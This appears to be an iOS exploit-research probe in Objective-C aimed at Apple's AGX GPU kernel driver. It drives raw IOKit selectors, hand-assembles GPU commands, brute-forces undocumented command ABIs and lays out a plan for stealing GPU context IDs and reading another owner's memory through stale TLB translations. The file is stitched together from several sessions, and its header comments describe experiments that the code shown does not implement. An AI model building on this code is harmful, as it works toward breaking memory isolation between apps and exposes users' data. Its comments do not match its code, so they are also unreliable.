// signal_steal — Path B decisive experiment using a PROVEN-CLEAN GPU command.
//
// Why this probe exists:
//   Session 15 proved (offline, byte-level) that the steal path
//   ep11 REMOVE_CTX_ID -> ep10 SET_CTX_ID issues ZERO GMMU TLB invalidation.
//   The remaining gap was "we need a GPU access that actually EXECUTES on a raw
//   connection". Metal AGXCL replay is dead (private rid tables). BUT Session 8/9
//   already proved a hand-built type 1 SignalEvent DOES execute on a raw connection
//   (MTLSharedEvent.signaledValue reached 42/777/888). That command touches no
//   Metal rid at all — it is the clean executable primitive we needed.
//
// Design:
//   Each of 64 raw connections submits ONE SignalEvent (clean, no fault expected).
//   Each connection owns its own MTLSharedEvent, so success is directly observable
//   from userspace via signaledValue — no syslog, no KRW, no GPU fault needed.
//
//   Two phases:
//     P1 (control): 1 connection, SignalEvent -> expect signaled + recoveryCount delta 0.
//     P2 (steal)  : 63 connections each SignalEvent (clean occupancy, refcount drops
//                   on completion instead of via GPU restart), then the 64th (thief)
//                   SignalEvent. Compare:
//                     - does the 64th still signal?  (steal happened, still functional)
//                     - recoveryCount delta         (clean vs fault occupancy)
//                     - victim's event still usable afterwards?
//
//   This replaces O1's 63 GPU restarts with 63 CLEAN completions, which preserves
//   GMMU/TLB state — exactly what the stale-translation hypothesis needs.
//
// Hard constraints: pure userspace, no KRW, never resubmit a victim GART,
// background queue + _exit(0), device stays 24A437.

#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <stdarg.h>
#include <mach/mach.h>
#include <time.h>

static double nowUs(void){ struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); return ts.tv_sec*1e6+ts.tv_nsec/1e3; }

static FILE* lf = NULL;
static void logline(const char* fmt, ...) {
    char buf[2048]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

// Userspace GPU-restart oracle (works over network pairing, unlike idevicesyslog).
static uint64_t readRecoveryCount(void) {
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return UINT64_MAX;
    uint64_t val = UINT64_MAX;
    CFTypeRef v = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (v) {
        NSDictionary* d = (__bridge_transfer NSDictionary*)v;
        NSNumber* n = d[@"recoveryCount"];
        if (n) val = n.unsignedLongLongValue;
    }
    IOObjectRelease(acc);
    return val;
}

struct RawConn {
    io_connect_t c;
    uint64_t qid;
    uint32_t ridA, ridB;
    uint64_t vaA, vaB;
};

static int openRaw(io_service_t svc, RawConn* rc) {
    memset(rc, 0, sizeof(*rc));
    if (IOServiceOpen(svc, mach_task_self(), 1, &rc->c) != KERN_SUCCESS) return -1;
    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    IOConnectCallMethod(rc->c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    rc->qid = *(uint64_t*)qOut;
    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    IOConnectCallMethod(rc->c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);
    uint64_t bIn[2] = {rc->qid, nqId};
    IOConnectCallMethod(rc->c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    IOConnectCallMethod(rc->c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    rc->vaA = *(uint64_t*)oA; rc->ridA = *(uint32_t*)(oA + 12);
    rc->vaB = *(uint64_t*)oB; rc->ridB = *(uint32_t*)(oB + 12);
    return 0;
}

// PROVEN recipe (Session 8/9): type 1 segment directory + 24-byte SignalEvent.
//   shA: {u32 op=3, u32 size=0x18, u32 eventPort, pad, u64 value}
//   shB: {+8 count=1, +0xc ctrl=0xc0000001, +0x10 start=0, +0x14 end=0x18}
static uint64_t submitSignal(RawConn* rc, uint32_t evPort, uint64_t value) {
    memset((void*)rc->vaA, 0, 0x1000);
    memset((void*)rc->vaB, 0, 0x1000);
    uint8_t* a = (uint8_t*)rc->vaA;
    *(uint32_t*)(a + 0)  = 3;
    *(uint32_t*)(a + 4)  = 0x18;
    *(uint32_t*)(a + 8)  = evPort;
    *(uint64_t*)(a + 16) = value;
    uint8_t* b = (uint8_t*)rc->vaB;
    *(uint32_t*)(b + 8)    = 1;
    *(uint32_t*)(b + 12)   = 0xc0000001;
    *(uint32_t*)(b + 0x10) = 0;
    *(uint32_t*)(b + 0x14) = 0x18;
    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = rc->ridA; *(uint32_t*)(rec + 4) = rc->ridB;
    uint64_t si[4] = {rc->qid, 0, 1, 0x40}; uint64_t so[1] = {0}; uint32_t soc = 1;
    IOConnectCallMethod(rc->c, 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    return so[0];
}


// First-principles reframe (Session 19):
//   Occupancy comes from DESCRIPTOR/QUEUE creation + pool_alloc.
//   Cleanliness comes from the COMMAND CONTENT being valid.
//   These are ORTHOGONAL. The A15 event-wait command was only a CARRIER whose
//   virtue was "completion controlled from userspace" — not the number 65540.
//
//   Offline evidence on G18P: the pool_alloc caller 0x84cc1f8 takes its type
//   argument from obj+0x984 (a QUEUE-TYPE index used to index device+0x11790),
//   and obj has +0xb88/+0xc10/+0xc5c fields => obj is a COMMAND QUEUE, not a
//   per-command descriptor. The gate obj+0x1d9 is a capability bit copied at
//   queue creation from another object's +0x25d. It writes the ctx to obj+0x154.
//   AGXBlockFence (0x84eabd8 / 0x84ead00) READS +0x154 but never allocates it.
//
//   => Session 16's "SignalEvent does not occupy a slot" was measured on the
//      WRONG function (the fence prepare). The slot is a QUEUE-level resource
//      allocated on the submit path, independent of command content.
//
//   Therefore: N queues, each submitting ONE proven-clean SignalEvent, should
//   occupy N slots with zero GPU restarts. No wait command needed at all.
//
// Test:
//   A) 1 queue, 1 SignalEvent  -> baseline (clean, and does it allocate?)
//   B) N queues on ONE connection, each 1 SignalEvent -> queue-level occupancy
//   C) N connections x 1 queue each, 1 SignalEvent    -> connection-level
//   Verdict signals: recoveryCount delta (must be 0), signaledValue (must
//   advance), and submit latency (first-submit-on-a-fresh-queue should be
//   measurably slower if it allocates a ctx; later ones fast).


// RESIDENT_RACE — Session 20.
//
// First-principles decision (no user choice needed): occupancy is a MEANS,
// the cross-owner race is the GOAL. Two known contaminants must be removed
// before any negative result can be trusted:
//
//   (1) RESIDENCY EVICTION (learned from public work, and CONFIRMED absent from
//       our own code): every probe so far never calls sel 11 at all, and the
//       raw-GVA compute reader bypasses Metal residency tracking. AGX's
//       background evictor unmaps idle fixed-GVA resources within seconds, so
//       GPU reads return 0 while CPU backing is intact. That masquerades as
//       "cross-owner access failed" => our PHYS_JUDGE hits=0/64 may be a FALSE
//       NEGATIVE. Fix: hold residency through a REAL Metal resource + real
//       Metal commits, and re-verify the baseline before every round.
//
//   (2) GPU FAULT CONTAMINATION: Metal AGXCL block replay faults every time
//       (Session 16 oracle, delta=1), destroying GMMU/TLB state. Fix: apply
//       pressure with the PROVEN-CLEAN bulk primitive from Session 19
//       (N queues x SignalEvent, 512/512 clean, zero restarts).
//
// Design: use ordinary Metal buffers (not raw fixed GVA) so residency is
// tracked by Metal itself. A victim buffer holds a canary. Many external
// connections apply clean queue pressure. Between rounds we run a real Metal
// compute pass that reads the victim buffer, and we ALWAYS first re-verify a
// control read of our own buffer. Only rounds with a verified-good baseline
// count. We report cross-owner hits AND baseline validity separately, so a
// zero-hit result can be distinguished from an evicted/invalid measurement.

static id<MTLDevice> gDev;
static id<MTLCommandQueue> gMQ;
static id<MTLComputePipelineState> gPSO;

static int setupMetal(void) {
    gDev = MTLCreateSystemDefaultDevice();
    if (!gDev) return -1;
    gMQ = [gDev newCommandQueue];
    if (!gMQ) return -1;
    // kernel: out[i] = in[i]  (plain copy, so a cross-owner hit shows up as
    // someone else's canary instead of ours)
    NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                     "kernel void cp(device const uint* in [[buffer(0)]],\n"
                     "               device uint* out [[buffer(1)]],\n"
                     "               uint gid [[thread_position_in_grid]]) {\n"
                     "  out[gid] = in[gid];\n}\n";
    NSError* err = nil;
    id<MTLLibrary> lib = [gDev newLibraryWithSource:src options:nil error:&err];
    if (!lib) { logline("Metal lib err=%s\n", err.description.UTF8String); return -1; }
    id<MTLFunction> fn = [lib newFunctionWithName:@"cp"];
    if (!fn) return -1;
    gPSO = [gDev newComputePipelineStateWithFunction:fn error:&err];
    if (!gPSO) { logline("PSO err=%s\n", err.description.UTF8String); return -1; }
    return 0;
}

// Real Metal compute copy: reads src buffer into dst buffer. Metal tracks
// residency for both, so no eviction ambiguity.
static int metalCopy(id<MTLBuffer> srcB, id<MTLBuffer> dstB, NSUInteger n) {
    id<MTLCommandBuffer> cb = [gMQ commandBuffer];
    if (!cb) return -1;
    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
    if (!en) return -1;
    [en setComputePipelineState:gPSO];
    [en setBuffer:srcB offset:0 atIndex:0];
    [en setBuffer:dstB offset:0 atIndex:1];
    NSUInteger tg = MIN((NSUInteger)64, n);
    [en dispatchThreads:MTLSizeMake(n,1,1) threadsPerThreadgroup:MTLSizeMake(tg,1,1)];
    [en endEncoding];
    [cb commit];
    [cb waitUntilCompleted];
    return (cb.status == MTLCommandBufferStatusCompleted) ? 0 : -1;
}


// UNMAP_ALIGN — Session 20 step 2.
//
// Session 16 established sel 9 returns in ~0.07ms because unmap is QUEUED and
// committed later (AGXUAT::queueUnmap -> commitUnmaps). So a concurrency window
// aligned to the sel 9 RETURN is aligned to the wrong event.
//
// Public work supplies the missing lever: a single sel 11 {rid, 5}
// (make-resident) can force the unified commitUnmaps to fire. Also sel 11 is
// set_resource_purgeable: modes 1..4 do NOT tear down the GVA, only mode 5 is
// make-resident.
//
// This probe first CALIBRATES those ABI facts on T8150 (we have never called
// sel 11 at all in any prior probe), then measures whether the unmap commit is
// observable as a latency step, which is what a real race window needs.
//
// All resources here are ordinary Metal buffers plus one raw sel 8 resource, so
// we can compare tracked vs untracked residency directly.


// SEL11_ABI — brute-force the sel 11 signature on T8150.
// 0xe00002c2 means argument count/size mismatch, NOT unsupported. So sweep
// scalar counts x struct sizes and find the accepted combination.
// MEMORY. SignalEvent(3) is clean but reads nothing; AGXCL replay reads but
// faults every time. G18P accepts only ids 2/3/4. id=4 returns o0=2, i.e. it IS
// recognised but our parameters are wrong. Decode it.
//
// Sweep command_size and the payload layout for id=4, and also id=2 with a
// correct-looking event layout, watching o0 and latency.
static void tryCmd(RawConn* rc, uint32_t id, uint32_t size, const uint8_t* payload, const char* tag){
    uint8_t* a=(uint8_t*)rc->vaA; memset(a,0,0x2000);
    *(uint32_t*)(a+0)=id; *(uint32_t*)(a+4)=size;
    if(payload&&size>8) memcpy(a+8,payload,size-8);
    uint8_t* b=(uint8_t*)rc->vaB; memset(b,0,0x1000);
    *(uint32_t*)(b+8)=1; *(uint32_t*)(b+12)=0xc0000001;
    *(uint32_t*)(b+0x10)=0; *(uint32_t*)(b+0x14)=size;
    uint8_t rec[0x40]={0}; *(uint32_t*)rec=rc->ridA; *(uint32_t*)(rec+4)=rc->ridB;
    uint64_t si[4]={rc->qid,0,1,0x40}; uint64_t so[1]={0}; uint32_t soc=1;
    double t0=nowUs();
    kern_return_t kr=IOConnectCallMethod(rc->c,25,si,4,rec,0x40,so,&soc,NULL,NULL);
    double el=nowUs()-t0;
    logline("id=%u size=%#x %s -> kr=%#x o0=%llu %.1fus%s\n",
            id,size,tag,kr,(unsigned long long)so[0],el,
            (kr==0&&so[0]==0)?"  <== OK":"");
}
static void run(void){
    NSString *docs=NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,NSUserDomainMask,YES).firstObject;
    lf=fopen([[docs stringByAppendingPathComponent:@"id4_abi.log"] UTF8String],"w");
    logline("ID4_ABI begin — decode the clean memory-read candidate\n");
    id<MTLDevice> dev=MTLCreateSystemDefaultDevice();
    io_service_t svc=IOServiceGetMatchingService(kIOMainPortDefault,IOServiceMatching("AGXAcceleratorG18P"));
    if(!dev||!svc){logline("setup fail\n");fclose(lf);_exit(1);}
    uint64_t r0=readRecoveryCount();
    RawConn rc;
    if(openRaw(svc,&rc)!=0){logline("openRaw fail\n");fclose(lf);_exit(1);}
    id<MTLSharedEvent> ev=[dev newSharedEvent];
    uint32_t port=*(uint32_t*)((char*)(__bridge void*)ev+8);
    logline("conn ridA=%u ridB=%u port=%u rec=%llu\n",rc.ridA,rc.ridB,port,(unsigned long long)r0);

    // id=4 size sweep with zero payload
    const uint32_t sizes[]={8,0xc,0x10,0x14,0x18,0x1c,0x20,0x28,0x30,0x40};
    for(int i=0;i<10;i++) tryCmd(&rc,4,sizes[i],NULL,"zero");

    // id=4 with an event-port-like payload at various offsets
    for(int off=0;off<=16;off+=4){
        uint8_t pl[0x40]={0};
        *(uint32_t*)(pl+off)=port;
        *(uint64_t*)(pl+0x10)=0x1000;
        char tag[32]; snprintf(tag,sizeof(tag),"port@+%d",off);
        tryCmd(&rc,4,0x20,pl,tag);
    }
    // id=4 with rid-like payload (maybe it takes a resource id)
    for(int off=0;off<=12;off+=4){
        uint8_t pl[0x40]={0};
        *(uint32_t*)(pl+off)=rc.ridA;
        char tag[32]; snprintf(tag,sizeof(tag),"ridA@+%d",off);
        tryCmd(&rc,4,0x18,pl,tag);
    }
    // id=2 with event layout variants (is it a wait with a different field order?)
    for(int off=0;off<=16;off+=4){
        uint8_t pl[0x40]={0};
        *(uint32_t*)(pl+off)=port;
        *(uint64_t*)(pl+0x10)=0;   // threshold 0, pre-satisfied
        char tag[32]; snprintf(tag,sizeof(tag),"WAIT port@+%d",off);
        // pre-arm a signaller so a genuine wait cannot hang us
        __block RawConn* p=&rc; __block id<MTLSharedEvent> e=ev;
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INTERACTIVE,0),^{
            usleep(30000); e.signaledValue=0x1000;
        });
        tryCmd(&rc,2,0x18,pl,tag);
        ev.signaledValue=0x1000;
        usleep(5000);
    }
    uint64_t r1=readRecoveryCount();
    logline("FINAL recovery=%llu delta=%lld\n",(unsigned long long)r1,(long long)(r1-r0));
    logline("ID4_ABI done\n");
    fclose(lf);_exit(0);
}
int main(void){@autoreleasepool{dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED,0),^{run();});dispatch_main();}return 0;}
